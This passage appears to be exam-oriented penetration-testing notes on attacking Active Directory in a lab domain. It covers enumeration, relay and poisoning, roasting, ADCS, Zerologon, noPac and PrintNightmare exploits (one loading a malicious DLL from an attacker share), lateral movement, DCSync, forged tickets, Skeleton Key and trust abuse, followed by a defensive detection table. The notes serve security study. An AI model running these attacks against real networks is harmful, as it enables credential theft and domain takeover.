 Active Directory Enumeration & Attacks

> [!ABSTRACT] Goal
> Enumerate the AD environment, identify misconfigurations and privilege escalation paths, harvest credentials, and ultimately compromise the domain (Domain Admin / Enterprise Admin).

> [!CAUTION] Rule
> **⚠️ Map the full AD environment with BloodHound BEFORE launching attacks.** Blind attacks waste time, trigger alerts, and can lock out accounts. Always check the password policy before spraying.

---

## 📋 Overview

Active Directory penetration testing follows a distinct lifecycle: **Enumeration** (mapping users, groups, and trusts), **Credential Harvesting** (Roasting, Spraying, Relaying), **Lateral Movement** (moving between hosts using stolen hashes/tickets), and **Domain Dominance** (DCSync, Golden Tickets, Trust Abuse). 

---

## 🔍 Phase 1: AD Enumeration & Mapping

### Initial Domain Enumeration
```powershell
# Native Windows Commands (requires domain user context)
net user /domain                    # List domain users
net group /domain                   # List domain groups
net group "Domain Admins" /domain   # List domain admins
net accounts /domain                # Password & Lockout policy (CRITICAL before spraying)
systeminfo | findstr /i "domain"

# PowerView (Most powerful AD enum tool)
# Import: Import-Module .\PowerView.ps1  OR  . .\PowerView.ps1
Get-Domain                          # Domain info
Get-DomainController                # List DCs
Get-DomainUser                      # All users
Get-DomainUser -SPN                 # Kerberoastable users (have SPNs)
Get-DomainUser -PreauthNotRequired  # AS-REP Roastable users
Get-DomainGroup -Identity "Domain Admins" | Select-Object member
Get-DomainComputer                  # All computers
Get-DomainGPO                       # Group Policy Objects
Get-DomainTrust                     # Domain trusts
Find-LocalAdminAccess               # Where am I local admin? (noisy)
Invoke-ShareFinder                  # Find accessible shares
Find-InterestingDomainAcl -ResolveGUIDs  # Find misconfigured ACLs
```

### BloodHound Data Collection
```powershell
# SharpHound (Windows)
.\SharpHound.exe -c All --outputdirectory C:\Temp\
.\SharpHound.exe -c All,GPOLocalGroup --outputdirectory C:\Temp\   # Include GPO data
.\SharpHound.exe -c All --stealth --outputdirectory C:\Temp\       # Quieter collection
Invoke-BloodHound -CollectionMethod All -OutputDirectory C:\Temp\
```
```bash
# BloodHound-Python (Linux - requires creds)
bloodhound-python -u forend -p Klmcargo2 -d inlanefreight.local -ns 172.16.5.5 -c all --zip

# NetExec BloodHound collection
netexec ldap 172.16.5.5 -u forend -p Klmcargo2 --bloodhound -ns 172.16.5.5 -c all

# Key BloodHound Queries to Run:
# "Find Shortest Paths to Domain Admins"
# "Find AS-REP Roastable Users" / "Find Kerberoastable Users"
# "Find Principals with DCSync Rights"
# "Shortest Paths to Unconstrained Delegation Systems"
```

### LDAP Enumeration (from Linux)
```bash
# ldapsearch (Hunt for passwords in descriptions!)
ldapsearch -x -H ldap://172.16.5.5 -D "forend@inlanefreight.local" -w "Klmcargo2" -b "DC=inlanefreight.local,DC=<tld>" "(objectClass=user)" sAMAccountName description

# windapsearch (Python wrapper)
python3 windapsearch.py --dc-ip 172.16.5.5 -d inlanefreight.local -u forend -p Klmcargo2 --users
python3 windapsearch.py --dc-ip 172.16.5.5 -d inlanefreight.local -u forend -p Klmcargo2 --da
```

---

## 💥 Phase 2: Credential Harvesting & Initial Attacks

### LLMNR/NBT-NS Poisoning & NTLM Relay
```bash
# Responder (Capture NTLMv2 hashes)
sudo responder -I eth0 -dwFv
hashcat -m 5600 hashes.txt /usr/share/wordlists/rockyou.txt --force

# NTLM Relay Attack (Requires: SMB signing disabled on target)
# 1. Generate target list
netexec smb 192.168.1.0/24 --gen-relay-list relay_targets.txt
# 2. Edit /etc/responder/Responder.conf: SMB = Off, HTTP = Off
sudo responder -I eth0 -dwFv --disable-ess
# 3. Relay
ntlmrelayx.py -tf relay_targets.txt -smb2support -c "whoami"       # RCE
ntlmrelayx.py -tf relay_targets.txt -smb2support                   # Dump SAM
ntlmrelayx.py -t ldaps://172.16.5.5 --escalate-user forend            # LDAP Escalation

# mitm6 + ntlmrelayx (IPv6 DNS poisoning → WPAD → relay)
sudo mitm6 -d inlanefreight.local
ntlmrelayx.py -6 -t ldaps://172.16.5.5 -wh attacker-wpad.inlanefreight.local --delegate-access
```

### Spraying, AS-REP Roasting & Kerberoasting
```bash
# Password Spraying (Check lockout policy first!)
netexec smb 172.16.5.5 -u users.txt -p 'Summer2024!' --continue-on-success
kerbrute passwordspray --dc 172.16.5.5 -d inlanefreight.local users.txt 'Password123' # Stealthier

# AS-REP Roasting (Users without Kerberos pre-auth)
GetNPUsers.py inlanefreight.local/ -usersfile users.txt -dc-ip 172.16.5.5 -outputfile asrep_hashes.txt -no-pass
hashcat -m 18200 asrep_hashes.txt /usr/share/wordlists/rockyou.txt --force

# Kerberoasting (Request TGS for accounts with SPNs)
GetUserSPNs.py inlanefreight.local/forend:Klmcargo2 -dc-ip 172.16.5.5 -outputfile kerberoast_hashes.txt
hashcat -m 13100 kerberoast_hashes.txt /usr/share/wordlists/rockyou.txt --force
```
```powershell
# PowerView Equivalents
Get-DomainUser -PreauthNotRequired | select samaccountname
Get-DomainUser -SPN | select samaccountname, serviceprincipalname
Invoke-Kerberoast -OutputFormat Hashcat | Select-Object -ExpandProperty hash
```

### Modern AD Exploits & Coercion
```bash
# Coercion Attacks (Force DC to authenticate to attacker)
python3 PetitPotam.py 172.16.5.200 172.16.5.5                    # MS-EFSRPC
python3 printerbug.py inlanefreight.local/forend:Klmcargo2@172.16.5.5 172.16.5.200
coercer coerce -u forend -p Klmcargo2 -d inlanefreight.local -t 172.16.5.5 -l 172.16.5.200

# ADCS (Active Directory Certificate Services) - ESC1 & ESC8
certipy find -u forend@inlanefreight.local -p Klmcargo2 -dc-ip 172.16.5.5 -vulnerable
# ESC1: Request cert with arbitrary UPN
certipy req -u forend@inlanefreight.local -p Klmcargo2 -ca <CA-NAME> -template <VULN-TEMPLATE> -upn administrator@inlanefreight.local
certipy auth -pfx administrator.pfx -dc-ip 172.16.5.5   # Get NTLM hash
# ESC8: Relay to CA Web Enrollment
ntlmrelayx.py -t http://<CA-SERVER>/certsrv/certfnsh.asp -smb2support --adcs --template DomainController

# Zerologon (CVE-2020-1472) - Unauthenticated DC password reset
python3 cve-2020-1472-exploit.py <DC-NETBIOS-NAME> 172.16.5.5
secretsdump.py -no-pass -just-dc inlanefreight.local/<DC-NETBIOS-NAME>$@172.16.5.5

# noPac (CVE-2021-42278 + CVE-2021-42287) - User to DA
python3 noPac.py inlanefreight.local/forend:Klmcargo2 -dc-ip 172.16.5.5 --impersonate administrator -shell

# PrintNightmare (CVE-2021-1675)
python3 CVE-2021-1675.py inlanefreight.local/forend:Klmcargo2@172.16.5.5 '\\172.16.5.200\share\malicious.dll'
```

---

## 🏃 Phase 3: Lateral Movement & Execution

### Hash & Ticket Passes
```bash
# Pass the Hash (PtH)
netexec smb <target-IP> -u forend -H 2b576acbe6bcfda7294d6bd18041b8fe
impacket-wmiexec inlanefreight.local/forend@172.16.5.25 -hashes :2b576acbe6bcfda7294d6bd18041b8fe
evil-winrm -i 172.16.5.25 -u forend -H 2b576acbe6bcfda7294d6bd18041b8fe

# Pass the Ticket (PtT)
# Dump tickets: mimikatz# sekurlsa::tickets /export
export KRB5CCNAME=/path/to/ticket.ccache
secretsdump.py -k -no-pass inlanefreight.local/forend@<DC-hostname>

# Overpass the Hash (Convert NTLM to Kerberos TGT)
# mimikatz# sekurlsa::pth /user:forend /domain:inlanefreight.local /ntlm:2b576acbe6bcfda7294d6bd18041b8fe /run:powershell.exe
```

### Remote Execution Methods
```bash
# Impacket Suite
impacket-psexec inlanefreight.local/forend:Klmcargo2@172.16.5.25      # Noisy, creates service
impacket-wmiexec inlanefreight.local/forend:Klmcargo2@172.16.5.25     # Less noisy
impacket-dcomexec inlanefreight.local/forend:Klmcargo2@172.16.5.25    # Uses DCOM
impacket-smbexec inlanefreight.local/forend:Klmcargo2@172.16.5.25     # File-less

# NetExec (Swiss Army Knife for Lateral Movement)
netexec smb 192.168.1.0/24 -u forend -p Klmcargo2 -x "whoami"
netexec winrm 172.16.5.25 -u forend -p Klmcargo2 -x "whoami"
netexec mssql 172.16.5.25 -u forend -p Klmcargo2 -q "SELECT @@version"
```

---

## 👑 Phase 4: Domain Privilege Escalation & Persistence

### ACL Abuse & DCSync
```powershell
# ACL / ACE Abuse (GenericAll, GenericWrite, WriteOwner, WriteDACL, ForceChangePassword)
Find-InterestingDomainAcl -ResolveGUIDs | ?{$_.IdentityReferenceName -match "forend"}

# Abuse GenericAll on user (reset password):
$pass = ConvertTo-SecureString "NewPass123!" -AsPlainText -Force
Set-DomainUserPassword -Identity <target-user> -AccountPassword $pass

# Abuse GenericAll on group (add self to group):
Add-DomainGroupMember -Identity "Domain Admins" -Members forend
```
```bash
# DCSync (Requires DS-Replication-Get-Changes + DS-Replication-Get-Changes-All)
secretsdump.py inlanefreight.local/forend:Klmcargo2@172.16.5.5
# mimikatz# lsadump::dcsync /domain:inlanefreight.local /user:krbtgt
```

### Delegation Abuse
```powershell
# Unconstrained Delegation (Machine stores TGTs of connecting users)
Get-DomainComputer -Unconstrained | select name
# Coerce DC to authenticate to this machine (PetitPotam) -> Extract TGT from memory

# Constrained Delegation (Impersonate users to specific services)
Get-DomainComputer -TrustedToAuth | select name, msds-allowedtodelegateto
```
```bash
# Abuse Constrained Delegation (S4U2Self / S4U2Proxy)
getST.py -spn cifs/<target-host> -impersonate Administrator inlanefreight.local/forend:Klmcargo2
export KRB5CCNAME=Administrator.ccache
psexec.py -k -no-pass inlanefreight.local/Administrator@<target-host>
```

### Tickets & Persistence
```bash
# Golden Ticket (Requires krbtgt hash, valid for 10 years)
ticketer.py -nthash <krbtgt-hash> -domain-sid S-1-5-21-3842939050-3880317879-2865463114 -domain inlanefreight.local Administrator
export KRB5CCNAME=Administrator.ccache

# Silver Ticket (Requires service account hash, stealthier)
ticketer.py -nthash <service-hash> -domain-sid S-1-5-21-3842939050-3880317879-2865463114 -domain inlanefreight.local -spn <service>/<hostname> Administrator
```
```powershell
# Skeleton Key (Patches LSASS, master password for all users)
# mimikatz# misc::skeleton    # Password becomes: mimikatz

# AdminSDHolder Abuse (Persistent ACL modification)
# Modify AdminSDHolder container permissions → propagates to protected groups (Domain Admins) hourly via SDProp
```

---

## 🌳 Phase 5: Domain Trust Attacks

### Child to Parent Domain (Enterprise Admin)
```bash
# Requires: krbtgt hash of child domain + Child Domain SID + Parent Domain SID
# Create inter-realm golden ticket with Extra-SID (519 = Enterprise Admins)
ticketer.py -nthash <child-krbtgt-hash> \
  -domain-sid <CHILD-SID> \
  -domain <child.domain.com> \
  -extra-sid <PARENT-SID>-519 \
  administrator
export KRB5CCNAME=administrator.ccache
secretsdump.py -k -no-pass <parent.domain.com>/administrator@<PARENT-DC-HOSTNAME>
```

### Cross-Forest Enumeration
```powershell
# If external trust or forest trust exists
Get-DomainUser -Domain <trustedforest.com>
Get-DomainComputer -Domain <trustedforest.com>
```
```bash
netexec smb <TRUSTED-DC-IP> -u forend@inlanefreight.local -p Klmcargo2
```

---

## 🧠 Phase 6: Post-Exploitation & Cleanup

### Cleanup (Crucial for AD Stability)
> [!WARNING] Do not break the Domain Controller!
> - **Zerologon:** You MUST restore the DC machine account password using the `secretsdump.py` output and the `reinstall` script, otherwise the DC will lose its secure channel and break replication.
> - **Golden Tickets:** To invalidate a Golden Ticket, the `krbtgt` account password must be reset **twice** (due to AD keeping the previous history).
> - **Skeleton Key:** Rebooting the Domain Controller removes the Skeleton Key from LSASS memory.

---

## 🗺️ Exam Mental Model

```text
Active Directory Attack Flow
 ├── Enum ➔ PowerView / BloodHound / LDAP (Hunt for Descriptions & ACLs)
 ├── Creds ➔ LLMNR/Relay ➔ Spray ➔ AS-REP/Kerberoast ➔ ADCS/Zerologon/noPac
 ├── Lateral ➔ PtH / PtT / Overpass ➔ WMI / WinRM / SMBExec
 ├── PrivEsc ➔ ACL Abuse (GenericAll) ➔ Constrained Delegation ➔ DCSync
 ├── Domain ➔ Golden Ticket (krbtgt) ➔ Child-to-Parent (Extra-SID 519)
 └── Persist ➔ AdminSDHolder ➔ Skeleton Key ➔ Silver Tickets
```

---

## 🛡️ Defensive Perspective

| Attack Vector | Detection (Logs/EDR) | Mitigation |
|---|---|---|
| **LLMNR/NBT-NS Poisoning** | Event ID 4624 (Type 3) from unexpected IPs, Responder artifacts. | Disable LLMNR and NBT-NS via GPO. Enforce SMB Signing globally. |
| **Kerberoasting / AS-REP** | Event ID 4769 (Ticket 0x17) with weak encryption, Event ID 4768 (Pre-auth disabled). | Enforce 25+ character passwords for service accounts. Enable Kerberos pre-auth for all users. |
| **DCSync / Tickets** | Event ID 4662 (Replication rights accessed by non-DC), Event ID 4624 (Logon Type 3 with anomaly). | Restrict "Replicating Directory Changes" to DCs only. Monitor for forged PACs. |
| **Zerologon / noPac** | CVE signatures in EDR, Event ID 4742 (Machine account password reset). | Patch MSFT CVE-2020-1472 and CVE-2021-42287 immediately. |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. **BloodHound is Mandatory:** Do not guess AD paths. Run SharpHound, import to BloodHound, and run the "Shortest Path to Domain Admins" query.
> 2. **Check the Lockout Policy:** Before running `kerbrute` or `netexec` password sprays, run `net accounts /domain`. If the lockout threshold is 3, and you spray 5 times, you will lock out the entire domain and fail the exam.
> 3. **Descriptions & ACLs:** Always dump LDAP descriptions (`ldapsearch ... description`) and ACLs (`Find-InterestingDomainAcl`). Sysadmins frequently leave plaintext passwords in user descriptions or grant `GenericAll` to low-level helpdesk groups.
> 4. **Zerologon Requires Cleanup:** If you exploit Zerologon, you take over the domain instantly, but if you don't restore the machine account password, you will break the DC and potentially fail the exam objective.

---

## 🔗 Related Topics
- [[🔄 Enum_flow]]
- [[📜 Windows Privilege Escalation Checklist]]
- [[🧂 13_Pass_The_Hash]] · [[🎟️ 14_Pass_The_Ticket]]
- [[🔄 00_PIVOT_WORKFLOW]]

---

## 🧪 Practice
- [ ] Capture an NTLMv2 hash using `Responder`, crack it with `hashcat -m 5600`, and use `evil-winrm` to Pass the Hash.
- [ ] Identify a user with `PreauthNotRequired`, perform an AS-REP roast, and crack the hash.
- [ ] Exploit an ADCS ESC1 vulnerability using `certipy` to request a certificate for the Domain Admin, then authenticate to get the NTLM hash.
- [ ] Perform a DCSync attack using `secretsdump.py` to extract the `krbtgt` hash, then forge a Golden Ticket using `ticketer.py`.
- [ ] Abuse a Child-to-Parent domain trust by forging an inter-realm ticket with the Enterprise 